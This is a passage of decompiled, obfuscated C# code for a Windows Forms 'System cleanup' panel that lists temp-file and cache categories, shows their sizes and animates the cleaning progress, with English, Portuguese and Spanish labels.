		[DebuggerHidden]
		private void SetStateMachine(IAsyncStateMachine _0008)
		{
			_000E.SetStateMachine(_0008);
		}

		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine _0008)
		{
			//ILSpy generated this explicit interface implementation from .override directive in SetStateMachine
			this.SetStateMachine(_0008);
		}
	}

	[StructLayout(LayoutKind.Auto)]
	private struct _0003 : IAsyncStateMachine
	{
		public int _0008;

		public AsyncVoidMethodBuilder _000E;

		public _0005_0010 _0006;

		private _0006 _0003;

		private List<_0003_2000_200B._0008> _0002;

		private long _0005;

		private int _000F;

		private TaskAwaiter<long> _0008_2001;

		private void MoveNext()
		{
			int num = _0008;
			_0005_0010 obj = _0006;
			try
			{
				if (num == 0)
				{
					goto IL_00c0;
				}
				if (obj._000E_2004 == (_0005)2)
				{
					_0002 = new List<_0003_2000_200B._0008>();
					for (int i = 0; i < obj.m__000E_2001.Count; i++)
					{
						if (obj.m__000E_2001[i]._0003 && obj.m__000E_2001[i]._0005 > 0)
						{
							_0002.Add(obj.m__000E_2001[i]);
						}
					}
					if (_0002.Count != 0)
					{
						obj._000E_2004 = (_0005)3;
						obj._000E_2006 = (obj._0006_2006 = 0f);
						obj._0003();
						_0005 = 0L;
						goto IL_00c0;
					}
				}
				goto end_IL_000e;
				IL_00c0:
				try
				{
					if (num != 0)
					{
						_000F = 0;
						goto IL_01e1;
					}
					TaskAwaiter<long> awaiter = _0008_2001;
					_0008_2001 = default(TaskAwaiter<long>);
					num = (_0008 = -1);
					goto IL_015a;
					IL_015a:
					long result = awaiter.GetResult();
					if (!obj.IsDisposed)
					{
						_0005 += result;
						_0003._0008._0005 = 0L;
						_0003._0008._0003 = false;
						obj._0006_2006 = ((float)_000F + 1f) / (float)_0002.Count;
						obj._0003();
						_0003 = null;
						_000F++;
						goto IL_01e1;
					}
					goto end_IL_000e;
					IL_01e1:
					if (_000F < _0002.Count)
					{
						_0003 = new _0006();
						_0003._0008 = _0002[_000F];
						awaiter = Task.Run((Func<long>)_0003._0008).GetAwaiter();
						if (!awaiter.IsCompleted)
						{
							num = (_0008 = 0);
							_0008_2001 = awaiter;
							_000E.AwaitUnsafeOnCompleted(ref awaiter, ref this);
							return;
						}
						goto IL_015a;
					}
				}
				catch (Exception)
				{
				}
				if (!obj.IsDisposed)
				{
					obj._0002_2006 = _0005;
					obj._000E_2004 = (_0005)4;
					obj._0003();
				}
				end_IL_000e:;
			}
			catch (Exception exception)
			{
				_0008 = -2;
				_0002 = null;
				_000E.SetException(exception);
				return;
			}
			_0008 = -2;
			_0002 = null;
			_000E.SetResult();
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

		[DebuggerHidden]
		private void SetStateMachine(IAsyncStateMachine _0008)
		{
			_000E.SetStateMachine(_0008);
		}

		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine _0008)
		{
			//ILSpy generated this explicit interface implementation from .override directive in SetStateMachine
			this.SetStateMachine(_0008);
		}
	}

	private enum _0005
	{

	}

	private sealed class _0006
	{
		public _0003_2000_200B._0008 _0008;

		internal long _0008()
		{
			return _0003_2000_200B._000E(this._0008);
		}
	}

	[Serializable]
	private sealed class _0008
	{
		public static readonly _0008 _0008 = new _0008();

		public static Comparison<_0003_2000_200B._0008> _000E;

		internal int _0008(_0003_2000_200B._0008 _0008, _0003_2000_200B._0008 _000E)
		{
			return _000E._0005.CompareTo(_0008._0005);
		}
	}

	private sealed class _000E
	{
		public List<_0003_2000_200B._0008> _0008;

		internal void _0008()
		{
			for (int i = 0; i < this._0008.Count; i++)
			{
				this._0008[i]._0005 = _0003_2000_200B._0008(this._0008[i]);
			}
		}
	}

	internal static readonly Color _0008 = Color.FromArgb(16, 16, 16);

	private static readonly Color m__000E = Color.FromArgb(39, 39, 39);

	private static readonly Color m__0006 = Color.FromArgb(26, 26, 26);

	private static readonly Color m__0003 = Color.FromArgb(232, 232, 232);

	private static readonly Color m__0002 = Color.FromArgb(106, 106, 106);

	private static readonly Color m__0005 = Color.FromArgb(58, 58, 58);

	private static readonly Color m__000F = Color.FromArgb(242, 242, 242);

	private static readonly Color m__0008_2001 = Color.FromArgb(15, 15, 15);

	private readonly List<_0003_2000_200B._0008> m__000E_2001;

	private readonly float[] m__0006_2001;

	private readonly float[] _0003_2001;

	private readonly double[] _0002_2001;

	private readonly _0003_2009_2002 _0005_2001;

	private _0003_2008_2007 _000F_2001;

	private int _0008_2004;

	private _0005 _000E_2004;

	private int _0006_2004 = -1;

	private bool _0003_2004;

	private bool _0002_2004;

	private float _0005_2004;

	private float _000F_2004;

	private double _0008_2006;

	private float _000E_2006;

	private float _0006_2006;

	private float _0003_2006;

	private long _0002_2006;

	private Action _0005_2006;

	internal bool _000F_2006;

	internal _0005_0010()
	{
		SetStyle(ControlStyles.UserPaint | ControlStyles.ResizeRedraw | ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer, value: true);
		DoubleBuffered = true;
		BackColor = _0005_0010._0008;
		this.m__000E_2001 = _0003_2000_200B._0008();
		this.m__0006_2001 = new float[this.m__000E_2001.Count];
		_0003_2001 = new float[this.m__000E_2001.Count];
		_0002_2001 = new double[this.m__000E_2001.Count];
		for (int i = 0; i < this.m__000E_2001.Count; i++)
		{
			this.m__0006_2001[i] = (this.m__000E_2001[i]._0003 ? 1f : 0f);
		}
		_0005_2001 = new _0003_2009_2002(this, 0.42f);
	}

	internal void _0008(Action _0008)
	{
		Action action = _0005_2006;
		Action action2;
		do
		{
			action2 = action;
			Action value = (Action)Delegate.Combine(action2, _0008);
			action = Interlocked.CompareExchange(ref _0005_2006, value, action2);
		}
		while ((object)action != action2);
	}

	internal void _000E(Action _0008)
	{
		Action action = _0005_2006;
		Action action2;
		do
		{
			action2 = action;
			Action value = (Action)Delegate.Remove(action2, _0008);
			action = Interlocked.CompareExchange(ref _0005_2006, value, action2);
		}
		while ((object)action != action2);
	}

	private int _0008()
	{
		return this.m__000E_2001.Count * 46;
	}

	private int _000E()
	{
		return 308;
	}

	internal int _0006()
	{
		return 100 + Math.Max(_0008(), _000E()) + 26;
	}

	private bool _0008()
	{
		if (_000E_2004 != (_0005)2)
		{
			return _000E_2004 == (_0005)4;
		}
		return true;
	}

	internal bool _000E()
	{
		return _000E_2004 == (_0005)3;
	}

	internal void _0008()
	{
		_0005_2001._0008(0f);
		_000E();
	}

	private int _0003()
	{
		return base.Width - 24 - 196 - 26;
	}

	private int _0002()
	{
		return _0003() - 16;
	}

	private int _0005()
	{
		return base.Width - 24 - 196;
	}

	private int _000F()
	{
		return 106;
	}

	private int _0008_2001()
	{
		return _000F() + 128 + 18;
	}

	private int _000E_2001()
	{
		return _0008_2001() + 66 + 14;
	}

	private int _0006_2001()
	{
		return _000E_2001() + 38 + 8;
	}

	private Rectangle _0008(int _0008)
	{
		int num = 16;
		int num2 = _0003() - num - 4;
		return new Rectangle(num, 100 + _0008 * 46, num2, 46);
	}

	private Rectangle _0008()
	{
		return new Rectangle(_0005(), _000E_2001(), 196, 38);
	}

	private Rectangle _000E()
	{
		return new Rectangle(_0005(), _0006_2001(), 196, 30);
	}

	private int _0008(Point _0008)
	{
		if (_0008.Y < 100)
		{
			return -1;
		}
		int num = (_0008.Y - 100) / 46;
		if (num < 0 || num >= this.m__000E_2001.Count)
		{
			return -1;
		}
		if (!this._0008(num).Contains(_0008))
		{
			return -1;
		}
		return num;
	}

	private async void _000E()
	{
		_000E obj = new _000E();
		if (_000E_2004 != (_0005)1 && _000E_2004 != (_0005)3)
		{
			_000E_2004 = (_0005)1;
			_000E_2006 = (_0006_2006 = 0f);
			_0003();
			obj._0008 = this.m__000E_2001;
			try
			{
				await Task.Run((Action)obj._0008);
			}
			catch (Exception)
			{
			}
			if (!base.IsDisposed)
			{
				_000E_2004 = (_0005)2;
				_0003();
			}
		}
	}

	private async void _0006()
	{
		if (_000E_2004 != (_0005)2)
		{
			return;
		}
		List<_0003_2000_200B._0008> list = new List<_0003_2000_200B._0008>();
		for (int i = 0; i < this.m__000E_2001.Count; i++)
		{
			if (this.m__000E_2001[i]._0003 && this.m__000E_2001[i]._0005 > 0)
			{
				list.Add(this.m__000E_2001[i]);
			}
		}
		if (list.Count == 0)
		{
			return;
		}
		_000E_2004 = (_0005)3;
		_000E_2006 = (_0006_2006 = 0f);
		_0003();
		long num = 0L;
		try
		{
			for (int j = 0; j < list.Count; j++)
			{
				_0006 obj = new _0006
				{
					_0008 = list[j]
				};
				long num2 = await Task.Run((Func<long>)obj._0008);
				if (base.IsDisposed)
				{
					return;
				}
				num += num2;
				obj._0008._0005 = 0L;
				obj._0008._0003 = false;
				_0006_2006 = ((float)j + 1f) / (float)list.Count;
				_0003();
			}
		}
		catch (Exception)
		{
		}
		if (!base.IsDisposed)
		{
			_0002_2006 = num;
			_000E_2004 = (_0005)4;
			_0003();
		}
	}

	private void _0003()
	{
		if (base.IsDisposed)
		{
			return;
		}
		if (!base.IsHandleCreated)
		{
			Invalidate();
			return;
		}
		if (!base.Visible)
		{
			if (_000F_2001 != null)
			{
				_000F_2001._0006();
			}
			return;
		}
		if (_000F_2001 == null)
		{
			_000F_2001 = new _0003_2008_2007(this, this._0002);
		}
		if (!_000F_2001._0008())
		{
			_0008_2004 = Environment.TickCount;
			_000F_2001._000E();
		}
		Invalidate();
	}

	private void _0002()
	{
		if (base.IsDisposed)
		{
			if (_000F_2001 != null)
			{
				_000F_2001._0006();
			}
			return;
		}
		int tickCount = Environment.TickCount;
		float num = (float)(tickCount - _0008_2004) / 1000f;
		_0008_2004 = tickCount;
		if (num <= 0f)
		{
			num = 0.016f;
		}
		if (num > 0.1f)
		{
			num = 0.1f;
		}
		bool flag = _0005_2001._0008();
		double num2 = 0.0;
		for (int i = 0; i < this.m__000E_2001.Count; i++)
		{
			float num3 = (this.m__000E_2001[i]._0003 ? 1f : 0f);
			this.m__0006_2001[i] = _0005_2007_200B._0008(this.m__0006_2001[i], num3, 14f, num);
			if (Math.Abs(this.m__0006_2001[i] - num3) < 0.004f)
			{
				this.m__0006_2001[i] = num3;
			}
			else
			{
				flag = true;
			}
			float num4 = ((i == _0006_2004 && _0008()) ? 1f : 0f);
			_0003_2001[i] = _0005_2007_200B._0008(_0003_2001[i], num4, 14f, num);
			if (Math.Abs(_0003_2001[i] - num4) < 0.004f)
			{
				_0003_2001[i] = num4;
			}
			else
			{
				flag = true;
			}
			double num5 = ((_000E_2004 == (_0005)1) ? _0002_2001[i] : ((double)this.m__000E_2001[i]._0005));
			double num6 = _0002_2001[i] + (num5 - _0002_2001[i]) * (1.0 - Math.Exp(-9.0 * (double)num));
			if (Math.Abs(num6 - num5) < 2048.0)
			{
				num6 = num5;
			}
			else
			{
				flag = true;
			}
			_0002_2001[i] = num6;
			if (this.m__000E_2001[i]._0003)
			{
				num2 += (double)this.m__000E_2001[i]._0005;
			}
		}
		if (_000E_2004 == (_0005)4)
		{
			num2 = _0002_2006;
		}
		double num7 = _0008_2006 + (num2 - _0008_2006) * (1.0 - Math.Exp(-9.0 * (double)num));
		if (Math.Abs(num7 - num2) < 2048.0)
		{
			num7 = num2;
		}
		else
		{
			flag = true;
		}
		_0008_2006 = num7;
		_0005_2004 = _0005_2007_200B._0008(_0005_2004, (_0003_2004 && _0008()) ? 1f : 0f, 13f, num);
		_000F_2004 = _0005_2007_200B._0008(_000F_2004, (_0002_2004 && _0008()) ? 1f : 0f, 13f, num);
		_000E_2006 = _0005_2007_200B._0008(_000E_2006, _0006_2006, 9f, num);
		if (Math.Abs(_000E_2006 - _0006_2006) > 0.004f)
		{
			flag = true;
		}
		if (_000E_2004 == (_0005)1 || _000E_2004 == (_0005)3)
		{
			_0003_2006 += num;
			flag = true;
		}
		Invalidate();
		if (!flag && _000F_2001 != null)
		{
			_000F_2001._0006();
		}
	}

	protected override void OnMouseMove(MouseEventArgs _0008)
	{
		base.OnMouseMove(_0008);
		int num = this._0008(_0008.Location);
		bool flag = this._0008().Contains(_0008.Location);
		bool flag2 = _000E().Contains(_0008.Location);
		if (num != _0006_2004 || flag != _0003_2004 || flag2 != _0002_2004)
		{
			_0006_2004 = num;
			_0003_2004 = flag;
			_0002_2004 = flag2;
			bool flag3 = this._0008() && (num >= 0 || flag || flag2);
			Cursor = (flag3 ? Cursors.Hand : Cursors.Default);
			_0003();
		}
	}

	protected override void OnMouseLeave(EventArgs _0008)
	{
		base.OnMouseLeave(_0008);
		_0006_2004 = -1;
		_0003_2004 = false;
		_0002_2004 = false;
		Cursor = Cursors.Default;
		_0003();
	}

	protected override void OnMouseClick(MouseEventArgs _0008)
	{
		base.OnMouseClick(_0008);
		if (_0008.Button != MouseButtons.Left)
		{
			return;
		}
		if (_000E_2004 == (_0005)4)
		{
			if (this._0008().Contains(_0008.Location))
			{
				if (_000F_2006)
				{
					_000E();
				}
				else
				{
					_0005_2006?.Invoke();
				}
			}
		}
		else
		{
			if (_000E_2004 != (_0005)2)
			{
				return;
			}
			if (_000E().Contains(_0008.Location))
			{
				_000E();
				return;
			}
			if (this._0008().Contains(_0008.Location))
			{
				_0006();
				return;
			}
			int num = this._0008(_0008.Location);
			if (num >= 0)
			{
				this.m__000E_2001[num]._0003 = !this.m__000E_2001[num]._0003;
				_0003();
			}
		}
	}

	private static Color _0008(Color _0008, int _000E)
	{
		return Color.FromArgb(_0008.A * _000E / 255, _0008.R, _0008.G, _0008.B);
	}

	protected override void OnPaintBackground(PaintEventArgs _0008)
	{
	}

	protected override void OnPaint(PaintEventArgs _0008)
	{
		Graphics graphics = _0008.Graphics;
		_0005_2007_200B._0008(graphics);
		SolidBrush solidBrush = new SolidBrush(_0005_0010._0008);
		try
		{
			graphics.FillRectangle(solidBrush, 0, 0, base.Width, base.Height);
		}
		finally
		{
			((IDisposable)solidBrush).Dispose();
		}
		using (GraphicsPath path = _0005_2007_200B._0008(new RectangleF(0.5f, 0.5f, (float)base.Width - 1f, (float)base.Height - 1f), 13.5f))
		{
			Pen pen = new Pen(_0005_0010.m__000E);
			try
			{
				graphics.DrawPath(pen, path);
			}
			finally
			{
				((IDisposable)pen).Dispose();
			}
		}
		float num = _0005_2007_200B._0008(_0005_2001._0008());
		if (!(num < 0.02f))
		{
			int num2 = (int)(255f * num);
			float num3 = (1f - num) * 10f;
			this._0008(graphics, num2, num3);
			this._0008(graphics, num2);
			_000E(graphics, num2, num);
			_0006(graphics, num2, num3);
		}
	}

	private void _0008(Graphics _0008, int _000E, float _0006)
	{
		Font font = _0006_2006_200B._0008(22f, (_000F_0010)500);
		Font font2 = _0006_2006_200B._0008(13f, (_000F_0010)400);
		SolidBrush solidBrush = new SolidBrush(_0005_0010._0008(_0005_0010.m__0003, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, _0006_2007_2002._0008("System cleanup", "Limpeza do sistema", "Limpieza del sistema"), font, solidBrush, 24f, 24f + _0006);
		}
		finally
		{
			((IDisposable)solidBrush).Dispose();
		}
		SolidBrush solidBrush2 = new SolidBrush(_0005_0010._0008(_0005_0010.m__0002, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, _0006_2007_2002._0008("Removes temp files and caches. No personal files.", "Remove temporários e caches. Nenhum arquivo pessoal.", "Elimina temporales y cachés. Ningún archivo personal."), font2, solidBrush2, 24f, 60f + _0006);
		}
		finally
		{
			((IDisposable)solidBrush2).Dispose();
		}
	}

	private string _0008()
	{
		return ((int)(_0003_2006 * 3f) % 4) switch
		{
			3 => "...", 
			2 => "..", 
			1 => ".", 
			_ => string.Empty, 
		};
	}

	private void _000E(Graphics _0008, int _000E, float _0006)
	{
		Font font = _0006_2006_200B._0008(14f, (_000F_0010)400);
		Font font2 = _0006_2006_200B._000E(12.5f, (_000F_0010)400);
		for (int i = 0; i < this.m__000E_2001.Count; i++)
		{
			float num = _0005_2007_200B._0008(_0005_0010._0008(_0006 * 1.45f - (float)i * 0.075f));
			if (num < 0.02f)
			{
				continue;
			}
			int num2 = (int)((float)_000E * num);
			float num3 = (1f - num) * 8f;
			Rectangle rectangle = this._0008(i);
			float num4 = (float)rectangle.Y + num3;
			if (_0003_2001[i] > 0.003f)
			{
				using GraphicsPath path = _0005_2007_200B._0008(new RectangleF(rectangle.X, num4 + 3f, rectangle.Width, 40f), 6f);
				SolidBrush solidBrush = new SolidBrush(_0005_0010._0008(Color.FromArgb(30, 30, 30), (int)((float)num2 * _0003_2001[i])));
				try
				{
					_0008.FillPath(solidBrush, path);
				}
				finally
				{
					((IDisposable)solidBrush).Dispose();
				}
			}
			if (i > 0)
			{
				Pen pen = new Pen(_0005_0010._0008(_0005_0010.m__0006, num2));
				try
				{
					_0008.DrawLine(pen, 24f, num4, _0002(), num4);
				}
				finally
				{
					((IDisposable)pen).Dispose();
				}
			}
			this._0008(_0008, new RectangleF(24f, num4 + 14f, 18f, 18f), this.m__0006_2001[i], num2);
			string text = ((_000E_2004 == (_0005)1 && _0002_2001[i] <= 0.0) ? "—" : _0003_2000_200B._0008(_0002_2001[i]));
			float num5 = _0005_2007_200B._0008(_0008, text, font2);
			SolidBrush solidBrush2 = new SolidBrush(_0005_0010._0008(this.m__000E_2001[i]._0003 ? _0005_0010.m__0003 : _0005_0010.m__0002, num2));
			try
			{
				_0005_2007_200B._0008(_0008, text, font2, solidBrush2, (float)_0002() - num5, num4 + (46f - _0005_2007_200B._0008(_0008, font2)) / 2f);
			}
			finally
			{
				((IDisposable)solidBrush2).Dispose();
			}
			int num6 = 56;
			string text2 = this._0008(_0008, this.m__000E_2001[i]._000E, font, (float)_0002() - num5 - 12f - (float)num6);
			SolidBrush solidBrush3 = new SolidBrush(_0005_0010._0008(this.m__000E_2001[i]._0003 ? _0005_0010.m__0003 : _0005_0010.m__0002, num2));
			try
			{
				_0005_2007_200B._0008(_0008, text2, font, solidBrush3, num6, num4 + (46f - _0005_2007_200B._0008(_0008, font)) / 2f);
			}
			finally
			{
				((IDisposable)solidBrush3).Dispose();
			}
		}
	}

	private static float _0008(float _0008)
	{
		if (!(_0008 < 0f))
		{
			if (!(_0008 > 1f))
			{
				return _0008;
			}
			return 1f;
		}
		return 0f;
	}

	private void _0008(Graphics _0008, RectangleF _000E, float _0006, int _0003)
	{
		if (_0006 < 0.999f)
		{
			using GraphicsPath path = _0005_2007_200B._0008(_000E, 4f);
			Pen pen = new Pen(_0005_0010._0008(_0005_0010.m__0005, _0003), 1.5f);
			try
			{
				_0008.DrawPath(pen, path);
			}
			finally
			{
				((IDisposable)pen).Dispose();
			}
		}
		if (_0006 <= 0.002f)
		{
			return;
		}
		RectangleF rectangleF = _000E;
		float num = (1f - _0006) * 7f;
		rectangleF.Inflate(0f - num, 0f - num);
		if (rectangleF.Width <= 0f || rectangleF.Height <= 0f)
		{
			return;
		}
		using (GraphicsPath path2 = _0005_2007_200B._0008(rectangleF, 4f))
		{
			SolidBrush solidBrush = new SolidBrush(_0005_0010._0008(_0005_0010.m__000F, (int)((float)_0003 * _0006)));
			try
			{
				_0008.FillPath(solidBrush, path2);
			}
			finally
			{
				((IDisposable)solidBrush).Dispose();
			}
		}
		if (_0006 <= 0.45f)
		{
			return;
		}
		float num2 = (_0006 - 0.45f) / 0.55f;
		Pen pen2 = new Pen(_0005_0010._0008(_0005_0010._0008, (int)((float)_0003 * num2)), 2.1f);
		try
		{
			pen2.StartCap = LineCap.Round;
			pen2.EndCap = LineCap.Round;
			pen2.LineJoin = LineJoin.Round;
			PointF pointF = new PointF(_000E.X + 4.4f, _000E.Y + 9.2f);
			PointF pointF2 = new PointF(_000E.X + 7.5f, _000E.Y + 12.3f);
			PointF pointF3 = new PointF(_000E.X + 13.6f, _000E.Y + 5.9f);
			_0008.DrawLines(pen2, new PointF[3] { pointF, pointF2, pointF3 });
		}
		finally
		{
			((IDisposable)pen2).Dispose();
		}
	}

	private void _0008(Graphics _0008, int _000E)
	{
		int y = 94;
		int y2 = 100 + Math.Max(this._0008(), this._000E());
		Pen pen = new Pen(_0005_0010._0008(_0005_0010.m__000E, _000E));
		try
		{
			_0008.DrawLine(pen, _0003(), y, _0003(), y2);
		}
		finally
		{
			((IDisposable)pen).Dispose();
		}
	}

	private void _0006(Graphics _0008, int _000E, float _0006)
	{
		float num = (float)_0005() + 98f;
		RectangleF rect = new RectangleF(num - 64f + 6f, (float)_000F() + _0006 + 6f, 116f, 116f);
		Pen pen = new Pen(_0005_0010._0008(Color.FromArgb(30, 30, 30), _000E), 10f);
		try
		{
			_0008.DrawEllipse(pen, rect);
		}
		finally
		{
			((IDisposable)pen).Dispose();
		}
		long num2 = this._000E();
		long num3 = this._0008();
		float num4 = ((num2 > 0) ? ((float)num3 / (float)num2) : 0f);
		Pen pen2 = new Pen(_0005_0010._0008(_0005_0010.m__0003, _000E), 10f);
		try
		{
			pen2.StartCap = LineCap.Round;
			pen2.EndCap = LineCap.Round;
			if (_000E_2004 == (_0005)1)
			{
				_0008.DrawArc(pen2, rect, _0003_2006 * 220f % 360f, 80f);
			}
			else
			{
				float num5 = ((_000E_2004 == (_0005)3) ? _0005_0010._0008(_000E_2006) : ((_000E_2004 == (_0005)4) ? 1f : _0005_0010._0008(num4))) * 360f;
				if (num5 > 0.5f)
				{
					_0008.DrawArc(pen2, rect, -90f, num5);
				}
			}
		}
		finally
		{
			((IDisposable)pen2).Dispose();
		}
		Font font = _0006_2006_200B._0008(21f, (_000F_0010)600);
		Font font2 = _0006_2006_200B._0008(11f, (_000F_0010)400);
		string text = _0003_2000_200B._0008(_0008_2006);
		string text2 = ((_000E_2004 == (_0005)4) ? _0006_2007_2002._0008("freed", "liberado", "liberado") : ((_000E_2004 == (_0005)3) ? _0006_2007_2002._0008("cleaning", "limpando", "limpiando") : _0006_2007_2002._0008("recoverable", "recuperável", "recuperable")));
		float num6 = (float)_000F() + _0006 + 64f;
		float num7 = _0005_2007_200B._0008(_0008, text, font);
		SolidBrush solidBrush = new SolidBrush(_0005_0010._0008(_0005_0010.m__0003, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, text, font, solidBrush, num - num7 / 2f, num6 - _0005_2007_200B._0008(_0008, font) / 2f - 8f);
		}
		finally
		{
			((IDisposable)solidBrush).Dispose();
		}
		float num8 = _0005_2007_200B._0008(_0008, text2, font2);
		SolidBrush solidBrush2 = new SolidBrush(_0005_0010._0008(_0005_0010.m__0002, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, text2, font2, solidBrush2, num - num8 / 2f, num6 + 8f);
		}
		finally
		{
			((IDisposable)solidBrush2).Dispose();
		}
		_0003(_0008, _000E, _0006);
		_0005(_0008, _000E, _0006);
		if (_000E_2004 != (_0005)4)
		{
			_0002(_0008, _000E, _0006);
		}
	}

	private void _0003(Graphics _0008, int _000E, float _0006)
	{
		Font font = _0006_2006_200B._0008(12f, (_000F_0010)400);
		Font font2 = _0006_2006_200B._000E(11.5f, (_000F_0010)400);
		Color[] array = new Color[3]
		{
			_0005_0010.m__0003,
			Color.FromArgb(154, 154, 154),
			Color.FromArgb(85, 85, 85)
		};
		List<_0003_2000_200B._0008> list = new List<_0003_2000_200B._0008>(this.m__000E_2001);
		list.Sort(_0005_0010._0008._0008._0008);
		int num = Math.Min(3, list.Count);
		float num2 = (float)_0008_2001() + _0006;
		for (int i = 0; i < num; i++)
		{
			string text;
			long num3;
			if (i == 2 && list.Count > 3)
			{
				text = _0006_2007_2002._0008("Others", "Outros", "Otros");
				num3 = 0L;
				for (int j = 2; j < list.Count; j++)
				{
					num3 += list[j]._0005;
				}
			}
			else
			{
				text = list[i]._000E;
				num3 = list[i]._0005;
			}
			float num4 = num2 + (float)(i * 22);
			SolidBrush solidBrush = new SolidBrush(_0005_0010._0008(array[i], _000E));
			try
			{
				_0008.FillRectangle(solidBrush, _0005(), num4 + 4f, 8f, 8f);
			}
			finally
			{
				((IDisposable)solidBrush).Dispose();
			}
			string text2 = this._0008(_0008, text, font, 124f);
			SolidBrush solidBrush2 = new SolidBrush(_0005_0010._0008(_0005_0010.m__0002, _000E));
			try
			{
				_0005_2007_200B._0008(_0008, text2, font, solidBrush2, _0005() + 15, num4);
			}
			finally
			{
				((IDisposable)solidBrush2).Dispose();
			}
			string text3 = _0003_2000_200B._0008(num3);
			float num5 = _0005_2007_200B._0008(_0008, text3, font2);
			SolidBrush solidBrush3 = new SolidBrush(_0005_0010._0008(_0005_0010.m__0003, _000E));
			try
			{
				_0005_2007_200B._0008(_0008, text3, font2, solidBrush3, (float)(_0005() + 196) - num5, num4 + 1f);
			}
			finally
			{
				((IDisposable)solidBrush3).Dispose();
			}
		}
	}

	private void _0002(Graphics _0008, int _000E, float _0006)
	{
		Rectangle rectangle = this._000E();
		RectangleF rectangleF = new RectangleF(rectangle.X, (float)rectangle.Y + _0006, rectangle.Width, rectangle.Height);
		using (GraphicsPath path = _0005_2007_200B._0008(rectangleF, 4f))
		{
			Pen pen = new Pen(_0005_0010._0008(_0005_0010.m__000E, _000E));
			try
			{
				_0008.DrawPath(pen, path);
			}
			finally
			{
				((IDisposable)pen).Dispose();
			}
		}
		string text = ((_000E_2004 == (_0005)1) ? (_0006_2007_2002._0008("Analyzing", "Analisando", "Analizando") + this._0008()) : _0006_2007_2002._0008("Analyze again", "Analisar de novo", "Analizar de nuevo"));
		Font font = _0006_2006_200B._0008(12f, (_000F_0010)400);
		Color color = _0005_2007_200B._0008(_0005_0010.m__0002, _0005_0010.m__0003, _000F_2004);
		float num = _0005_2007_200B._0008(_0008, text, font);
		SolidBrush solidBrush = new SolidBrush(_0005_0010._0008(color, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, text, font, solidBrush, rectangleF.X + (rectangleF.Width - num) / 2f, rectangleF.Y + (rectangleF.Height - _0005_2007_200B._0008(_0008, font)) / 2f);
		}
		finally
		{
			((IDisposable)solidBrush).Dispose();
		}
	}

	private string _0008(Graphics _0008, string _000E, Font _0006, float _0003)
	{
		if (string.IsNullOrEmpty(_000E) || _0005_2007_200B._0008(_0008, _000E, _0006) <= _0003)
		{
			return _000E;
		}
		while (_000E.Length > 1 && _0005_2007_200B._0008(_0008, _000E + "…", _0006) > _0003)
		{
			_000E = _000E.Substring(0, _000E.Length - 1);
		}
		return _000E + "…";
	}

	private void _0005(Graphics _0008, int _000E, float _0006)
	{
		Rectangle rectangle = this._0008();
		RectangleF rectangleF = new RectangleF(rectangle.X, (float)rectangle.Y + _0006, rectangle.Width, rectangle.Height);
		bool flag;
		string text;
		if (_000E_2004 == (_0005)4)
		{
			flag = true;
			text = (_000F_2006 ? _0006_2007_2002._0008("Analyze again", "Analisar de novo", "Analizar de nuevo") : _0006_2007_2002._0008("Close", "Fechar", "Cerrar"));
		}
		else if (_000E_2004 == (_0005)3)
		{
			flag = false;
			text = _0006_2007_2002._0008("Cleaning", "Limpando", "Limpiando") + this._0008();
		}
		else
		{
			flag = _000E_2004 == (_0005)2 && this._0008() > 0;
			text = _0006_2007_2002._0008("Clean", "Limpar", "Limpiar");
		}
		Color color = (flag ? _0005_2007_200B._0008(_0005_0010.m__000F, Color.White, _0005_2004) : Color.FromArgb(34, 34, 34));
		Color color2 = (flag ? _0005_0010.m__0008_2001 : Color.FromArgb(120, 120, 120));
		using (GraphicsPath path = _0005_2007_200B._0008(rectangleF, 4f))
		{
			SolidBrush solidBrush = new SolidBrush(_0005_0010._0008(color, _000E));
			try
			{
				_0008.FillPath(solidBrush, path);
			}
			finally
			{
				((IDisposable)solidBrush).Dispose();
			}
		}
		Font font = _0006_2006_200B._0008(12.5f, (_000F_0010)500);
		float num = _0005_2007_200B._0008(_0008, text, font);
		SolidBrush solidBrush2 = new SolidBrush(_0005_0010._0008(color2, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, text, font, solidBrush2, rectangleF.X + (rectangleF.Width - num) / 2f, rectangleF.Y + (rectangleF.Height - _0005_2007_200B._0008(_0008, font)) / 2f);
		}
		finally
		{
			((IDisposable)solidBrush2).Dispose();
		}
	}

	private long _0008()
	{
		long num = 0L;
		for (int i = 0; i < this.m__000E_2001.Count; i++)
		{
			if (this.m__000E_2001[i]._0003)
			{
				num += this.m__000E_2001[i]._0005;
			}
		}
		return num;
	}

	private long _000E()
	{
		long num = 0L;
		for (int i = 0; i < this.m__000E_2001.Count; i++)
		{
			num += this.m__000E_2001[i]._0005;
		}
		return num;
	}

	protected override void Dispose(bool _0008)
	{
		if (_0008)
		{
			if (_000F_2001 != null)
			{
				_000F_2001.Dispose();
				_000F_2001 = null;
			}
			if (_0005_2001 != null)
			{
				_0005_2001.Dispose();
			}
		}
		base.Dispose(_0008);
	}
}
public sealed class _0005_0016 : _0002_2005_2002
{
	private new sealed class _0002
	{
		public _0005_0016 _0008;

		public string _000E;

		public int _0006;

		public Func<(string, string), bool> _0003;

		internal bool _0008((string, string) _0008)
		{
			return _0005_0016._0008(this._0008.m__0003_2001[_0006].Item1, _0008, _000E);
		}
	}

	private sealed class _0002_2001
	{
		public _0006_2005_2002 _0008;

		internal void _0008(object _0008, PaintEventArgs _000E)
		{
			Pen pen = new Pen(_0005_0016.m__0005, 1f);
			try
			{
				Rectangle rect = new Rectangle(0, 0, this._0008._0006() - 1, this._0008._0003() - 1);
				_000E.Graphics.DrawRectangle(pen, rect);
			}
			finally
			{
				((IDisposable)pen).Dispose();
			}
		}
	}

	private sealed class _0002_2004 : _0006_200A_2007
	{
		private new string m__0008 = string.Empty;

		private new string m__000E = string.Empty;

		private new string m__0006 = string.Empty;

		private new Image _0003;

		private new EventHandler _0002;

		private new bool _0005;

		private bool _000F;

		public _0002_2004()
		{
